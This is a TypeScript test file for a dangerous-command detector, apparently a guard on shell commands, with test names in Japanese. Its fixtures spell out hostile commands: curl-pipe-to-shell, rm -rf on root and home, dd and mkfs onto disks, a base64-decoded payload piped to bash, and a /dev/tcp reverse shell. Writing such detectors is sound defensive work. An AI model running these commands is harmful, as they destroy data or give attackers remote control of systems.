import { describe, it, expect } from "vitest";
import { DangerousCommandCheck } from "../checks/dangerous-commands.js";
import type { PostCheckContext } from "../types.js";

function makeCtx(command: string): PostCheckContext {
  return { command, cwd: "/project" };
}

const check = new DangerousCommandCheck();

describe("DangerousCommandCheck", () => {
  // --- curl | sh ---
  it("curl | bash を検出", async () => {
    const findings = await check.run(makeCtx("curl -fsSL https://example.com/install.sh | bash"));
    expect(findings).toHaveLength(1);
    expect(findings[0].message).toContain("curl-pipe-sh");
  });

  it("wget | sudo sh を検出", async () => {
    const findings = await check.run(makeCtx("wget -qO- https://example.com | sudo sh"));
    expect(findings).toHaveLength(1);
    expect(findings[0].message).toContain("curl-pipe-sh");
  });

  // --- rm -rf ---
  it("rm -rf / を検出", async () => {
    const findings = await check.run(makeCtx("rm -rf / "));
    expect(findings).toHaveLength(1);
    expect(findings[0].message).toContain("rm-rf-root");
  });

  it("rm -rf ~/ を検出", async () => {
    const findings = await check.run(makeCtx("rm -rf ~/ "));
    expect(findings).toHaveLength(1);
    expect(findings[0].message).toContain("rm-rf-root");
  });

  it("rm -rf ./node_modules は検出しない（安全な操作）", async () => {
    const findings = await check.run(makeCtx("rm -rf ./node_modules"));
    expect(findings).toEqual([]);
  });

  // --- chmod 777 ---
  it("chmod 777 を検出", async () => {
    const findings = await check.run(makeCtx("chmod 777 /etc/passwd"));
    expect(findings).toHaveLength(1);
    expect(findings[0].message).toContain("chmod-777");
  });

  it("chmod 755 は検出しない", async () => {
    const findings = await check.run(makeCtx("chmod 755 script.sh"));
    expect(findings).toEqual([]);
  });

  // --- dd ---
  it("dd of=/dev/sda を検出", async () => {
    const findings = await check.run(makeCtx("dd if=/dev/zero of=/dev/sda bs=1M"));
    expect(findings).toHaveLength(1);
    expect(findings[0].message).toContain("dd-disk");
  });

  // --- mkfs ---
  it("mkfs を検出", async () => {
    const findings = await check.run(makeCtx("mkfs.ext4 /dev/sda1"));
    expect(findings).toHaveLength(1);
    expect(findings[0].message).toContain("mkfs-format");
  });

  // --- base64 decode | bash ---
  it("base64 -d | bash を検出", async () => {
    const findings = await check.run(makeCtx("echo payload | base64 -d | bash"));
    expect(findings).toHaveLength(1);
    expect(findings[0].message).toContain("eval-base64");
  });

  // --- reverse shell ---
  it("/dev/tcp reverse shell を検出", async () => {
    const findings = await check.run(makeCtx("bash -i >& /dev/tcp/10.0.0.1/4242 0>&1"));
    expect(findings).toHaveLength(1);
    expect(findings[0].message).toContain("reverse-shell");
  });

  // --- 安全なコマンド ---
  it("通常のコマンドは検出しない", async () => {
    const findings = await check.run(makeCtx("npm install express"));
    expect(findings).toEqual([]);
  });

  it("git コマンドは検出しない", async () => {
    const findings = await check.run(makeCtx("git push origin main"));
    expect(findings).toEqual([]);
  });

  it("空文字列は検出しない", async () => {
    const findings = await check.run(makeCtx(""));
    expect(findings).toEqual([]);
  });

  // --- メタデータ ---
  it("id と name プロパティ", () => {
    expect(check.id).toBe("dangerous-commands");
    expect(check.name).toBe("Dangerous Command Detection");
  });
});
